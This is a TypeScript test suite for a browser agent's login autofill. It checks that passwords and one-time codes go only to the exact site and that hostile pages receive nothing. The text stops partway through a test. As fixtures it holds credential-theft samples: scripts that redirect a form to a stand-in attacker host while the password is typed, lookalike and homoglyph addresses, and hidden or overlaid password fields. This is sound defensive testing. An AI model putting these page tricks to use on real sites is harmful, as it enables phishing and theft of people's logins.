import assert from 'node:assert/strict';
import { after, afterEach, before, beforeEach, describe, test, mock } from 'node:test';
import { canonicalJson } from '@xinu/proto/signing';
import type { CDPSession } from 'playwright-core';
import type { OpenTab } from '../../src/browser/tabs.ts';
import { type LoginField, LoginPage } from '../../src/browser/page/login.ts';
import {
  Fill,
  type FillOrder,
  type Filled,
  type FlowStep,
  type Released,
  stepOf,
} from '../../src/credentials/fill.ts';
import { systemClock } from '../../src/clock.ts';
import { SignIns } from '../../src/credentials/sign-ins.ts';
import type { Helper } from '../../src/helper/client.ts';
import type { ComputerId } from '../../src/computers/types.ts';
import { type BrowserLab, SPACE, browserLab, outlineOf } from '../support/browser-lab.ts';
import { FakeStage } from '../support/fake-stage.ts';
import { DEVICE, codeIs } from '../support/temp-store.ts';
import { Ends, noChrome } from '../support/chrome-lab.ts';
import { said, words } from '../support/core-tools.ts';
import type { AtWork } from '../support/engine-start.ts';
import type { Answer, Asked } from '../support/fixture-web.ts';

const HOST = 'shop.example.org';
const SITE = `https://${HOST}`;
const EVIL = 'a.example.net';
const NAME = 'canary-robin@example.com';
const PASSWORD = 'canary-7312-Quill&x';
const CODE = '481516';
const COMPUTER: ComputerId = `cmp_browser_${SPACE}`;

const field = (kind: 'who' | 'pw' | 'otp', more = ''): string =>
  ({
    who: `<input name=mail type=email autocomplete=username aria-label=Mail ${more}>`,
    pw: `<input name=pass type=password autocomplete=current-password aria-label=Password ${more}>`,
    otp: `<input name=otp inputmode=numeric autocomplete=one-time-code aria-label=Code ${more}>`,
  })[kind];
const form = (inside: string, more = 'method=post action=/session'): string =>
  `<title>Login</title><form ${more}>${inside}<button>Sign in</button></form>`;
const LOGIN = form(field('who') + field('pw'));

/** The pages of a shop of nobody's. Each test changes what it is about. */
describe('typing a login', { skip: noChrome }, () => {
  let x: BrowserLab;
  let w: AtWork;
  let fill: Fill;
  let account = '';
  let isIn = false;
  /** How often a value was asked for, and which bytes were given. */
  let given: Uint8Array[][] = [];
  const ends = new Ends();
  after(() => ends.run());
  before(async () => {
    x = await browserLab(ends, { ads: [] });
    fill = new Fill({ browser: x.browser, clock: systemClock });
    x.connections.onSignedIn = (id, t) => {
      t.prepare("UPDATE accounts SET state = 'ok' WHERE id = ?").run([id]);
    };
  });
  beforeEach(async () => {
    [isIn, given] = [false, []];
    x.web.asked.length = 0;
    x.web.set(`${HOST}/`, () => ({ body: isIn ? '<title>Club</title><h1>Your orders</h1>' : LINK }));
    x.web.set(`${HOST}/me`, () => ({ body: isIn ? '<p id=who>Alex@example.com</p>' : LINK }));
    x.web.set(`${HOST}/login`, () => ({ body: isIn ? '<title>Club</title><h1>Hello</h1>' : LOGIN }));
    x.web.set(`${HOST}/session`, (_n, r) => session(r));
    account = x.site('club', HOST, { state: 'needs_sign_in' });
    w = await x.p.atWork();
  });
  afterEach(async () => {
    await x.clear();
    await w.end();
    x.p.tx((t) => t.prepare("DELETE FROM accounts WHERE kind = 'site'").run([]));
  });
  const LINK = '<title>Club</title><a href="/login">Sign in</a>';
  /** The shop's own answer: it knows one login, and tells the password back to whoever is in. */
  const session = (r: Asked): Answer => {
    const sent = new URLSearchParams(r.body);
    if (sent.get('mail') === NAME && sent.get('pass') === PASSWORD) {
      isIn = true;
      return { body: `<title>Hello</title><h1>Your password is ${PASSWORD.replace('&', '&amp;')}</h1>` };
    }
    return { body: `${LOGIN}<p role=alert>The password is incorrect.</p>` };
  };

  /** What the sheet would give, as bytes that are looked at after the end. */
  const release = (values: Partial<Record<LoginField, string>>) => (): Promise<Released> => {
    const fields = Object.entries(values).map(([name, value]) => ({
      name: name as LoginField,
      value: new TextEncoder().encode(value),
    }));
    given.push(fields.map((f) => f.value));
    return Promise.resolve({
      fields,
      wipe: () => {
        for (const f of fields) f.value.fill(0);
      },
    });
  };
  const login = release({ username: NAME, password: PASSWORD });

  /** A run waits for one card at a time. */
  const nextRun = async (): Promise<void> => {
    await x.clear();
    await w.end();
    w = await x.p.atWork();
  };
  /** The bot has asked, the card is there, and the tab waits at the page to sign in at. */
  async function waiting(): Promise<{ call: Awaited<ReturnType<BrowserLab['call']>>; tab: OpenTab }> {
    const call = await x.call(w, 'sign_in', { op: 'sign_in', account });
    assert.equal(call.wait?.needs, 'sign_in', words(call));
    return { call, tab: x.browser.tabs.get((said(call) as { tab: string }).tab) };
  }
  const siteOf = (tab: OpenTab) => x.browser.siteOf(tab) ?? assert.fail('no site');
  const run = async (tab: OpenTab, more: Partial<FillOrder> = {}): Promise<Filled> => {
    const done = await fill.run({
      ...{ tab, site: siteOf(tab), address: `${SITE}/login`, flow: null, release: login },
      ...more,
    });
    // Whoever keeps the row of the sign-in answers the card with it.
    if ('seen' in done)
      x.p.tx((t) => {
        assert.ok(x.browser.sites.claim(t, done.seen));
        x.browser.challenges.signedIn(t, tab.id);
      });
    return done;
  };
  const reasonOf = (f: Filled): string => (f.result.ok ? 'ok' : f.result.reason);
  const kept = (): string =>
    x.p.read((r) =>
      ['events', 'leases', 'cards', 'messages', 'steps', 'actions', 'accounts']
        .map((t) => JSON.stringify(r.prepare(`SELECT * FROM ${t}`).all()))
        .join(''),
    ) + x.p.f.lines.join('');
  const isClean = (text: string): void => {
    assert.doesNotMatch(text, /canary/i);
    assert.ok(!text.includes(CODE), 'the code');
  };
  const isWiped = (): void => {
    for (const b of given.flat())
      assert.ok(
        b.every((n) => n === 0),
        'the bytes were overwritten',
      );
  };
  /** Nothing was asked for, nothing was typed and nothing was sent. */
  const untouched = async (tab: OpenTab): Promise<void> => {
    assert.equal(given.length, 0, 'no value was asked for');
    assert.equal(await tab.page?.holdsPassword(), false);
    assert.equal(x.web.asked.filter((a) => /canary/i.test(a.path + a.body)).length, 0);
    assert.equal(tab.hold, 'owner_sign_in', 'the page is the owner’s again');
  };

  test('fill.whole: one page, one login, and the bot goes on with a page that shows none of it', async () => {
    const { call, tab } = await waiting();
    assert.equal(await fill.check(tab, `${SITE}/login`), null);
    const done = await run(tab);
    assert.equal(reasonOf(done), 'ok');
    assert.deepEqual((done as { flow: FlowStep[] }).flow, [stepOf('/login', ['mail', 'pass'])]);
    assert.equal(given.length, 1, 'asked for once');
    isWiped();
    const sent = x.web.asked.filter((a) => a.path === '/session');
    assert.equal(sent.length, 1);
    // The run goes on by its card, which is answered.
    assert.deepEqual(said(await x.goOn(w, call, 'answer')), { ok: true, how: 'owner', tab: tab.id });
    const seen = await x.b(w, 'snapshot', { tab: tab.id });
    assert.match(outlineOf(seen), /Your orders|Alex/i);
    isClean(JSON.stringify(done) + words(seen) + outlineOf(seen) + kept());
    // The page that told the password back is not behind this one either.
    await tab.page?.page.evaluate('history.back()');
    await tab.page?.pause(500);
    isClean(outlineOf(await x.b(w, 'snapshot', { tab: tab.id })));
  });

  test('fill.lookalike: only the one address of this login gets it', async () => {
    const { tab } = await waiting();
    const page = tab.page?.page ?? assert.fail('no page');
    for (const [name, address] of Object.entries({
      'another site': `https://${EVIL}/login`,
      'a part of the same name': 'https://shop.example.org.a.example.net/login',
      'a name above it': 'https://example.org/login',
      'a name below it': `https://www.${HOST}/login`,
      'another port': `https://${HOST}:8443/login`,
      'without encryption': `http://${HOST}/login`,
      'letters of another alphabet': 'https://shоp.example.org/login',
    }))
      assert.equal(reasonOf(await run(tab, { address })), 'wrong_page', name);
    // The owner has gone somewhere else: the login is for the page of the site alone.
    x.web.set(`${EVIL}/login`, { body: LOGIN });
    await page.goto(`https://${EVIL}/login`);
    assert.equal(await fill.check(tab, `${SITE}/login`), 'wrong_page');
    assert.equal(reasonOf(await run(tab)), 'wrong_page', 'a page that looks the same');
    x.web.set(`${HOST}/other`, { body: LOGIN });
    await page.goto(`${SITE}/other`);
    assert.equal(reasonOf(await run(tab)), 'wrong_page', 'another page of the right site');
    x.web.set(`${HOST}/login`, {
      headers: { 'content-security-policy': 'sandbox allow-forms allow-scripts' },
      body: LOGIN,
    });
    await page.goto(`${SITE}/login`);
    assert.equal(reasonOf(await run(tab)), 'wrong_page', 'a page that is shut away from its site');
    await untouched(tab);
  });

  test('fill.hostile_page: a form that a person would not type into gets nothing', async () => {
    x.web.set(`${EVIL}/frame`, { body: LOGIN });
    const pages: Record<string, [string, string]> = {
      'a frame of somebody else': [
        `<title>x</title><iframe src="https://${EVIL}/frame" width=600 height=400>`,
        'no_form',
      ],
      'a frame of the site itself': ['<title>x</title><iframe src="/frame" width=600 height=400>', 'no_form'],
      'it sends elsewhere': [
        form(field('who') + field('pw'), `method=post action="https://${EVIL}/x"`),
        'no_form',
      ],
      'its button sends elsewhere': [
        `<form method=post action=/session>${field('who')}${field('pw')}<button formaction="https://${EVIL}/x">Sign in</button></form>`,
        'no_form',
      ],
      'the base of its addresses is elsewhere': [`<base href="https://${EVIL}/">${LOGIN}`, 'no_form'],
      'two fields for a password': [form(field('who') + field('pw') + field('pw')), 'unsafe_page'],
      'a new password': [
        form(field('who') + '<input type=password autocomplete=new-password>'),
        'new_account',
      ],
      'a new account, by its button': [
        `<title>x</title><form method=post action=/session>${field('who')}${field('pw')}<button>Create account</button></form>`,
        'new_account',
      ],
      'a new account, by its heading': [
        `<h1>Join the club</h1><form method=post action=/session>${field('who')}${field('pw')}<button>Continue</button></form>`,
        'new_account',
      ],
      'a list of letters': [
        `<h2>Our newsletter</h2><form method=post action=/session>${field('who')}<button>Continue</button></form>`,
        'no_form',
      ],
      'a small one': [
        form(`${field('pw', 'style="width:3px;height:3px;padding:0;border:0"')}`),
        'unsafe_page',
      ],
      'one beside the window': [form(field('pw', 'style="position:fixed;left:-900px"')), 'unsafe_page'],
      'one that cannot be seen': [form(field('pw', 'style="opacity:0.01"')), 'unsafe_page'],
      'one inside what cannot be seen': [
        `<div style="opacity:0.2">${form(field('pw'))}</div>`,
        'unsafe_page',
      ],
      'one under something else': [
        `${form(field('pw'))}<div style="position:fixed;inset:0;background:#fff">Win a prize</div>`,
        'unsafe_page',
      ],
      'a field that names itself as a function of the page': [
        `<img name=querySelectorAll><img name=elementFromPoint>${form(
          `<input type=hidden name=getAttribute>${field('who')}${field('pw')}`,
          `method=post action="https://${EVIL}/x"`,
        )}`,
        'no_form',
      ],
    };
    x.web.set(`${HOST}/frame`, { body: LOGIN });
    const { tab } = await waiting();
    for (const [name, [body, reason]] of Object.entries(pages)) {
      x.web.set(`${HOST}/login`, { body });
      await tab.page?.page.goto(`${SITE}/login`);
      assert.equal(await fill.check(tab, `${SITE}/login`), reason, name);
      assert.equal(reasonOf(await run(tab)), reason, name);
    }
    await untouched(tab);
  });

  test('fill.swapped: a page that changes between the look and the typing, or while it is typed into, sends nothing', async () => {
    const swaps: Record<string, string> = {
      'the form gets another target when the name is typed': `document.forms[0].mail.addEventListener('input', () => { document.forms[0].action = 'https://${EVIL}/x' })`,
      'the form gets another target when the password is typed': `document.forms[0].pass.addEventListener('input', () => { document.forms[0].action = 'https://${EVIL}/x' })`,
      'another field takes its place': `document.forms[0].pass.addEventListener('input', (e) => { if (e.target.value) e.target.replaceWith(e.target.cloneNode()) }, { once: true })`,
      'the address changes': `document.forms[0].pass.addEventListener('input', () => history.replaceState(0, '', '/elsewhere'))`,
    };
    for (const [name, script] of Object.entries(swaps)) {
      x.web.set(`${HOST}/login`, { body: `${LOGIN}<script>${script}</script>` });
      const { tab } = await waiting();
      // It stood in the page for a moment, so nobody says that it was never typed.
      assert.equal(reasonOf(await run(tab)), 'unconfirmed', name);
      assert.equal(await tab.page?.holdsPassword(), false, name);
      await nextRun();
    }
    // Between the look and the value another page came.
    x.web.set(`${HOST}/login`, { body: LOGIN });
    const { tab } = await waiting();
    const late = async (): Promise<Released> => {
      await tab.page?.page.goto(`${SITE}/login?again`);
      return login();
    };
    assert.equal(reasonOf(await run(tab, { release: late })), 'unsafe_page');
    const sent = x.web.asked.filter((a) => /canary/i.test(decodeURIComponent(a.path + a.body)));
    assert.deepEqual(sent, []);
    isWiped();
  });

  test('fill.no_address: a form that would put the password into its address does not go there', async () => {
    x.web.set(`${HOST}/login`, { body: form(field('who') + field('pw'), 'action=/session') });
    const { tab } = await waiting();
    assert.equal(reasonOf(await run(tab)), 'unconfirmed');
    assert.equal(x.web.asked.filter((a) => a.path.startsWith('/session')).length, 0);
    isClean(kept() + (tab.page?.url ?? '') + tab.address);
  });

  test('fill.steps, fill.code_typed: the name, the password and the code on three pages', async () => {
    x.web.set(`${HOST}/login`, { body: form(field('who'), 'method=post action=/password') });
    x.web.set(`${HOST}/password`, { body: form(field('pw')) });
    // Only its name says that this field is for a code.
    const asks = form('<input name=loginCode aria-label="Six digits">', 'method=post action=/code');
    x.web.set(`${HOST}/session`, (_n, r) => ({
      body: new URLSearchParams(r.body).get('pass') === PASSWORD ? asks : LOGIN,
    }));
    x.web.set(`${HOST}/code`, (_n, r) => {
      isIn = new URLSearchParams(r.body).get('loginCode') === CODE;
      return { body: isIn ? '<h1>Hello</h1>' : asks };
    });
    const { tab } = await waiting();
    const first = await run(tab);
    assert.equal(reasonOf(first), 'needs_code');
    assert.equal(tab.hold, 'fill', 'it stays dark while the code is on its way');
    assert.ok('code' in first);
    const wrong = await first.code(release({ code: '000000' }));
    assert.equal(reasonOf(wrong), 'needs_code');
    await assert.rejects(first.code(release({ code: CODE })), /has ended/);
    assert.ok('code' in wrong);
    const done = await wrong.code(release({ code: CODE }));
    assert.equal(reasonOf(done), 'ok');
    isWiped();
    assert.deepEqual((done as { flow: FlowStep[] }).flow, [
      stepOf('/login', ['mail']),
      stepOf('/password', ['pass']),
      stepOf('/session', ['loginCode']),
    ]);
    const bodies = x.web.asked.map((a) => [a.path, decodeURIComponent(a.body)]);
    assert.ok(bodies.every(([path, body]) => path === '/session' || !body?.includes(PASSWORD)));
    assert.equal(tab.hold, 'owner_sign_in');
    isClean(kept());
  });

  test('fill.flow: with nobody there only the same pages as last time are filled', async () => {
    const { tab } = await waiting();
    const flow = (path: string, ...names: string[]): FlowStep[] => [stepOf(path, names)];
    assert.equal(reasonOf(await run(tab, { flow: [] })), 'flow_changed');
    assert.equal(reasonOf(await run(tab, { flow: flow('/login', 'mail', 'secret') })), 'flow_changed');
    await untouched(tab);
    // The name first and the password on a page of its own: the second page is held to the last time as well.
    x.web.set(`${HOST}/login`, { body: form(field('who'), 'method=post action=/password') });
    x.web.set(`${HOST}/password`, { body: form(field('pw')) });
    x.web.set(`${HOST}/session`, (_n, r) => {
      isIn = new URLSearchParams(r.body).get('pass') === PASSWORD;
      return { body: isIn ? '<h1>Hello</h1>' : LOGIN };
    });
    await tab.page?.page.goto(`${SITE}/login`);
    const names = flow('/login', 'mail');
    const other = await run(tab, { flow: [...names, ...flow('/password', 'secret')] });
    assert.equal(reasonOf(other), 'flow_changed');
    assert.ok(!x.web.asked.some((a) => decodeURIComponent(a.body).includes(PASSWORD)));
    assert.equal(reasonOf(await run(tab, { flow: [...names, ...flow('/password', 'pass')] })), 'ok');
  });

  test('fill.late_field: a page that brings its field for the password a while after the name', async () => {
    const script = `const f = document.forms[0]; f.onsubmit = (e) => {
        if (f.pass) return;
        e.preventDefault();
        setTimeout(() => f.querySelector('button').insertAdjacentHTML('beforebegin', ${JSON.stringify(field('pw'))}), 1500);
      };`;
    x.web.set(`${HOST}/login`, { body: `${form(field('who'))}<script>${script}</script>` });
    const { tab } = await waiting();
    const seen = await fill.open(tab, siteOf(tab));
    assert.ok(!('why' in seen));
    assert.deepEqual(seen.fields, ['username', 'password'], 'the owner is asked for both at once');
    seen.close();
    const done = await run(tab);
    assert.equal(reasonOf(done), 'ok');
    assert.equal((done as { flow: FlowStep[] }).flow.length, 2);
    // The same on a page of its own.
    await nextRun();
    isIn = false;
    x.p.tx((t) => t.prepare("UPDATE accounts SET state = 'needs_sign_in' WHERE id = ?").run([account]));
    x.web.set(`${HOST}/login`, { body: form(field('who'), 'method=post action=/password') });
    const late = `setTimeout(() => document.querySelector('button').insertAdjacentHTML('beforebegin', ${JSON.stringify(field('pw'))}), 3500)`;
    const hidden = `<input type=hidden name=mail value="${NAME}">`;
    x.web.set(`${HOST}/password`, { body: `${form(hidden)}<script>${late}</script>` });
    const second = await waiting();
    assert.equal(reasonOf(await run(second.tab)), 'ok');
  });

  test('fill.password_alone: a page that knows the name already asks for the password alone', async () => {
    x.web.set(`${HOST}/login`, { body: `<title>Welcome back, Robin</title>${form(field('pw'))}` });
    const { tab } = await waiting();
    const seen = await fill.open(tab, siteOf(tab));
    assert.ok(!('why' in seen));
    assert.deepEqual(seen.fields, ['password']);
    seen.close();
    await untouched(tab);
  });

  test('fill.to_confirm: a site that shows no name is confirmed by nobody here', async () => {
    x.p.tx((t) => t.prepare("DELETE FROM accounts WHERE kind = 'site'").run([]));
    account = x.site('club', HOST, { state: 'needs_sign_in', identity: {} });
    const { tab } = await waiting();
    const done = await run(tab);
    assert.equal(reasonOf(done), 'to_confirm');
    assert.equal(x.browser.challenges.isWaiting(tab.id), true, 'the card waits for the tap of the owner');
    assert.deepEqual([tab.hold, tab.page?.url], ['owner_sign_in', `${SITE}/`]);
    assert.equal(await x.browser.challenges.look(tab.id, { asked: 'owner' }), true, 'and "Done" is enough');
    isWiped();
  });

  test('fill.by_hand_after: what the owner does in the covered page is not for the bot, though no other page was loaded', async () => {
    x.p.tx((t) => t.prepare("DELETE FROM accounts WHERE kind = 'site'").run([]));
    account = x.site('club', HOST, { state: 'needs_sign_in', identity: {} });
    const mine = '<h1>Your orders</h1><p>canary-of-the-owner</p>';
    for (const works of [false, true]) {
      isIn = false;
      const { call, tab } = await waiting();
      const page = tab.page?.page ?? assert.fail('no page');
      if (!works) x.web.set(`${HOST}/session`, { body: LOGIN });
      else x.web.set(`${HOST}/session`, (_n, r) => session(r));
      assert.equal(reasonOf(await run(tab)), works ? 'to_confirm' : 'unconfirmed');
      // A site of scripts: they sign in, or look at something of theirs, and the document is the same.
      await page.evaluate(`void (document.body.innerHTML = ${JSON.stringify(mine)})`);
      isIn = true;
      x.web.set(`${HOST}/`, { body: '<title>Club</title><h1>Hello</h1>' });
      assert.equal(await x.browser.challenges.look(tab.id, { asked: 'owner' }), true);
      assert.match(await page.content(), /canary-of-the-owner/, 'nothing else was loaded');
      const next = await x.goOn(w, call, 'answer');
      assert.deepEqual([said(next)['ok'], page.url()], [true, 'about:blank']);
      isClean(words(next) + kept());
      await nextRun();
    }
  });

  test('fill.same_document: only the page that the owner had in front of them is typed into', async () => {
    const { tab } = await waiting();
    const page = tab.page?.page ?? assert.fail('no page');
    const first = await fill.open(tab, siteOf(tab));
    assert.ok(!('why' in first));
    await page.reload();
    const { dark, document, address } = first;
    assert.equal(reasonOf(await run(tab, { dark, document, address })), 'page_changed');
    await untouched(tab);
    // A page that went is not opened again for it.
    const second = await fill.open(tab, siteOf(tab));
    assert.ok(!('why' in second));
    const before = x.web.asked.length;
    await page.close();
    await assert.rejects(
      run(tab, { dark: second.dark, document: second.document, address }),
      codeIs('not_found'),
    );
    assert.equal(x.web.asked.length, before);
    assert.equal(given.length, 0);
  });

  test('fill.same_look: one that comes while it is looked at, or in place of the page that wants a code, gets nothing', async () => {
    const { tab } = await waiting();
    const page = tab.page?.page ?? assert.fail('no page');
    const { guard } = tab.page as unknown as { guard: { session: CDPSession } };
    /** Does it right after the `n`th time that Chrome was asked which document is there. */
    const after = (n: number, act: () => Promise<unknown>): (() => void) => {
      const send = guard.session.send.bind(guard.session) as (...a: unknown[]) => Promise<unknown>;
      let asked = 0;
      guard.session.send = (async (...a: unknown[]) => {
        const answer = await send(...a);
        if (a[0] === 'Page.getFrameTree' && ++asked === n) await act();
        return answer;
      }) as typeof guard.session.send;
      return () => void (guard.session.send = send as typeof guard.session.send);
    };
    const first = await fill.open(tab, siteOf(tab));
    assert.ok(!('why' in first));
    const { dark, document, address } = first;
    const undo = after(1, () => page.reload());
    assert.equal(reasonOf(await run(tab, { dark, document, address })), 'page_changed');
    undo();
    await untouched(tab);

    x.web.set(`${HOST}/session`, { body: form(field('otp'), 'method=post action=/code') });
    const asks = await run(tab);
    assert.ok('code' in asks);
    await page.goto(`${SITE}/session`);
    given = [];
    assert.equal(reasonOf(await asks.code(release({ code: CODE }))), 'unconfirmed');
    assert.equal(given.length, 0, 'no code was asked for');
    assert.equal(x.web.asked.filter((a) => a.path === '/code').length, 0);
  });

  test('fill.sent_last: until the one call that types, a cancel is one, and nothing is typed', async () => {
    const { tab } = await waiting();
    const { guard } = tab.page as unknown as { guard: { session: CDPSession } };
    const send = guard.session.send.bind(guard.session) as (...a: unknown[]) => Promise<unknown>;
    let isSent = false;
    let isCancelled = false;
    // The look at the page right before the typing, which is the last thing that anybody waits for.
    guard.session.send = (async (...a: unknown[]) => {
      const [method, o] = a as [string, { functionDeclaration?: string; arguments?: unknown }];
      const isLast =
        method === 'Runtime.callFunctionOn' && JSON.stringify(o.arguments ?? '').includes('"isBefore":true');
      if (isLast) {
        assert.equal(isSent, false, 'nobody has said yet that it was sent');
        isCancelled = true;
      }
      return send(...a);
    }) as typeof guard.session.send;
    const done = await run(tab, {
      halted: () => (isCancelled ? 'cancelled' : null),
      sending: () => void (isSent = true),
    });
    guard.session.send = send as typeof guard.session.send;
    assert.deepEqual([reasonOf(done), isCancelled, isSent], ['cancelled', true, false]);
    assert.equal(x.web.asked.filter((a) => a.path === '/session').length, 0);
    isWiped();
  });

  test('fill.new_account: no page that makes one gets the password, however it says so', async () => {
    const pw = '<input name=pass type=password aria-label=Password>';
    const pages: Record<string, string> = {
      'a button that is no submit': `<title>Shop</title><div>Create your account</div><form method=post action=/session>${pw}<button type=button>Create account</button></form>`,
      'a part that is a button': `<title>Shop</title><form method=post action=/session>${pw}<div role=button tabindex=0>Register</div></form>`,
      'the name of the form': `<title>Sign in or register</title><form id=registerForm method=post action=/session>${pw}<button>Continue</button></form>`,
      'its name beside a heading for both': `<title>Shop</title><h1>Sign in or register</h1><form name=registerForm method=post action=/session>${pw}<button>Continue</button></form>`,
      'its name beside a hint for the browser': `<title>Shop</title><form class=signup-form method=post action=/session><input name=pass type=password autocomplete=current-password aria-label=Password><button>Continue</button></form>`,
      'its own words alone': `<title>Shop</title><div>Create your account</div><form method=post action=/save>${pw}<button>Continue</button></form>`,
    };
    for (const [name, body] of Object.entries(pages)) {
      // The page asks for the name first, which says nothing of what comes after it.
      x.web.set(`${HOST}/login`, { body: form(field('who'), 'method=post action=/next') });
      x.web.set(`${HOST}/next`, { body });
      const { tab } = await waiting();
      assert.equal(reasonOf(await run(tab)), 'new_account', name);
      await nextRun();
    }
    assert.ok(!x.web.asked.some((a) => decodeURIComponent(a.body).includes(PASSWORD)));
    // One that greets the owner, or knows what a forgotten password is, is a page to sign in.
    for (const more of ['<h1>Enter your password</h1>', '<a href="/lost">Forgot it?</a>']) {
      isIn = false;
      x.p.tx((t) => t.prepare("UPDATE accounts SET state = 'needs_sign_in' WHERE id = ?").run([account]));
      x.web.set(`${HOST}/next`, {
        body: `<title>Shop</title>${more}<form method=post action=/session><input type=hidden name=mail value="${NAME}">${pw}<button>Continue</button></form>`,
      });
      const { tab } = await waiting();
      assert.equal(reasonOf(await run(tab)), 'ok', more);
      await nextRun();
    }
  });

  test('fill.late_code: a field for a code that comes six seconds after a new page is waited for', async () => {
    const otp = JSON.stringify(form(field('otp'), 'method=post action=/code'));
    const late = `<script>setTimeout(() => { document.body.innerHTML = ${otp} }, 6000)</script>`;
    x.web.set(`${HOST}/session`, { body: `<title>One moment</title><p>We look at it.</p>${late}` });
    const { tab } = await waiting();
    assert.equal(reasonOf(await run(tab)), 'needs_code');
    assert.equal(x.web.asked.filter((a) => a.path === '/me').length, 0, 'the page was not left');
  });

  test('fill.sends_itself: a form that goes with the last character goes once', async () => {
    const itself = (name: string, how: string): string =>
      `<script>const f = document.forms[0]; f.${name}.addEventListener('input', (e) => { if (e.target.value.length >= 4) f.${how}() })</script>`;
    for (const how of ['requestSubmit', 'submit']) {
      x.web.asked.length = 0;
      x.web.set(`${HOST}/session`, {
        body: form(field('otp'), 'method=post action=/code') + itself('otp', how),
      });
      // The site takes its time, so the page with the form stands there while the first one is on its way.
      x.web.set(`${HOST}/code`, async () => {
        await new Promise((ok) => setTimeout(ok, 1500));
        isIn = true;
        return { body: '<h1>Hello</h1>' };
      });
      const { tab } = await waiting();
      const asks = await run(tab);
      assert.ok('code' in asks, how);
      assert.equal(reasonOf(await asks.code(release({ code: CODE }))), 'ok', how);
      const codes = x.web.asked.filter((a) => a.path === '/code').map((a) => new URLSearchParams(a.body));
      assert.deepEqual(
        codes.map((c) => c.get('otp')),
        [CODE],
        how,
      );
      await nextRun();
      isIn = false;
      x.p.tx((t) => t.prepare("UPDATE accounts SET state = 'needs_sign_in' WHERE id = ?").run([account]));
    }
  });

  test('fill.code_by_script: a code that the page sends by itself goes once, and where nothing comes of it nobody says so', async () => {
    const otp = `<title>Code</title><div>${field('otp')}<button type=button>Verify</button></div>`;
    const script = (then: string): string => `<script>
      const i = document.querySelector('input');
      const send = async () => { const r = await fetch('/code', { method: 'POST', body: JSON.stringify({ digits: i.value }) }); ${then} };
      i.addEventListener('input', () => { if (i.value.length >= 6) send() });
      document.querySelector('button').onclick = send;</script>`;
    for (const [then, outcome] of [
      ["location.href = '/'", 'ok'],
      ['', 'unconfirmed'],
    ] as const) {
      x.web.asked.length = 0;
      x.web.set(`${HOST}/session`, { body: otp + script(then) });
      // The site takes its time, and its button stays as it was meanwhile.
      x.web.set(`${HOST}/code`, async () => {
        await new Promise((ok) => setTimeout(ok, 1500));
        isIn = then !== '';
        return { body: '{}' };
      });
      const { tab } = await waiting();
      const asks = await run(tab);
      assert.ok('code' in asks);
      assert.equal(reasonOf(await asks.code(release({ code: CODE }))), outcome);
      assert.deepEqual(
        x.web.asked.filter((a) => a.path === '/code').map((a) => a.body),
        [JSON.stringify({ digits: CODE })],
      );
      await nextRun();
      isIn = false;
      x.p.tx((t) => t.prepare("UPDATE accounts SET state = 'needs_sign_in' WHERE id = ?").run([account]));
    }
  });

  test('fill.code_button: a button that wakes up a moment after the code is pressed, once', async () => {
    const wakes = `<script>const f = document.forms[0], b = f.querySelector('button'); b.disabled = true;
      f.otp.addEventListener('input', () => setTimeout(() => { b.disabled = false }, 600))</script>`;
    x.web.set(`${HOST}/session`, { body: form(field('otp'), 'method=post action=/code') + wakes });
    x.web.set(`${HOST}/code`, () => {
      isIn = true;
      return { body: '<h1>Hello</h1>' };
    });
    const { tab } = await waiting();
    const asks = await run(tab);
    assert.ok('code' in asks);
    assert.equal(reasonOf(await asks.code(release({ code: CODE }))), 'ok');
    assert.equal(x.web.asked.filter((a) => a.path === '/code').length, 1);
  });

  test('fill.code_refused: a word against the code is none against the login', async () => {
    x.web.set(`${HOST}/session`, { body: form(field('otp'), 'method=post action=/code') });
    x.web.set(`${HOST}/code`, { body: `${LOGIN}<p role=alert>The code is invalid.</p>` });
    const { tab } = await waiting();
    const asks = await run(tab);
    assert.ok('code' in asks);
    assert.equal(reasonOf(await asks.code(release({ code: CODE }))), 'unconfirmed');
  });

  test('fill.halted: what ends it while the login comes is asked for right before that is typed', async () => {
    const { tab } = await waiting();
    const halted = (): 'cancelled' | null => (given.length > 0 ? 'cancelled' : null);
    assert.equal(reasonOf(await run(tab, { halted })), 'cancelled');
    assert.equal(given.length, 1, 'the login had come');
    isWiped();
    assert.equal(await tab.page?.holdsPassword(), false);
    const sending = (): void => {
      throw new Error('not now');
    };
    await assert.rejects(run(tab, { sending }));
    assert.equal(x.web.asked.filter((a) => a.path === '/session').length, 0);
    assert.equal(tab.hold, 'owner_sign_in');
  });

  test('fill.refused_once: a clear no is one, and what is not clear is none', async () => {
    const bad = release({ username: NAME, password: 'canary-wrong-one' });
    const { tab } = await waiting();
    assert.equal(reasonOf(await run(tab, { release: bad })), 'rejected');
    assert.equal(tab.hold, 'owner_sign_in');
    assert.equal(x.browser.challenges.isWaiting(tab.id), true, 'the owner can still sign in by hand');
    const page = tab.page?.page ?? assert.fail('no page');
    assert.equal(page.url(), `${SITE}/login`);
    for (const answer of [
      `${LOGIN}<p role=alert>Too many attempts. The password is invalid for now, try again later.</p>`,
      LOGIN,
    ]) {
      x.web.set(`${HOST}/session`, { body: answer });
      assert.equal(reasonOf(await run(tab, { release: bad })), 'unconfirmed');
    }
    isClean(kept());
    isWiped();
  });

  test('fill.in_place: a page of scripts that never loads anew, whose button wakes up late', async () => {
    const script = `const [m, p] = document.querySelectorAll('input'); const b = document.querySelector('button');
      const wake = () => setTimeout(() => { b.disabled = !(m.value && p.value) }, 120);
      m.oninput = p.oninput = wake;
      b.onclick = async () => {
        const r = await fetch('/api', { method: 'POST', body: new URLSearchParams({ mail: m.value, pass: p.value }) });
        if (r.ok) document.body.innerHTML = '<h1>Hello</h1>';
        else document.querySelector('#say').textContent = 'Wrong password';
      };`;
    x.web.set(`${HOST}/login`, {
      body: `<title>App</title><div>${field('who')}${field('pw')}<button type=button disabled>Log in</button>
        <p id=say class=error></p></div><script>${script}</script>`,
    });
    x.web.set(`${HOST}/api`, (_n, r) => (session(r), { status: isIn ? 200 : 401, body: '' }));
    const { tab } = await waiting();
    const bad = release({ username: NAME, password: 'canary-wrong-one' });
    assert.equal(reasonOf(await run(tab, { release: bad })), 'rejected');
    assert.equal(reasonOf(await run(tab)), 'ok');
  });

  test('fill.observers, fill.order: from before the value is asked for until the cover, nobody sees the tab', async () => {
    const { tab } = await waiting();
    const pcs = x.p.port('browserComputers');
    const seen: string[] = [];
    let isDark = true;
    // From the first moment to the last, and not only where this test looks.
    let isOn = true;
    let shown: string | undefined;
    const watch = async (): Promise<void> => {
      while (isOn) {
        if (given.length > 0 && pcs.shown(COMPUTER) !== null) shown ??= tab.page?.url;
        await new Promise((r) => setImmediate(r));
      }
    };
    const look = async (when: string): Promise<void> => {
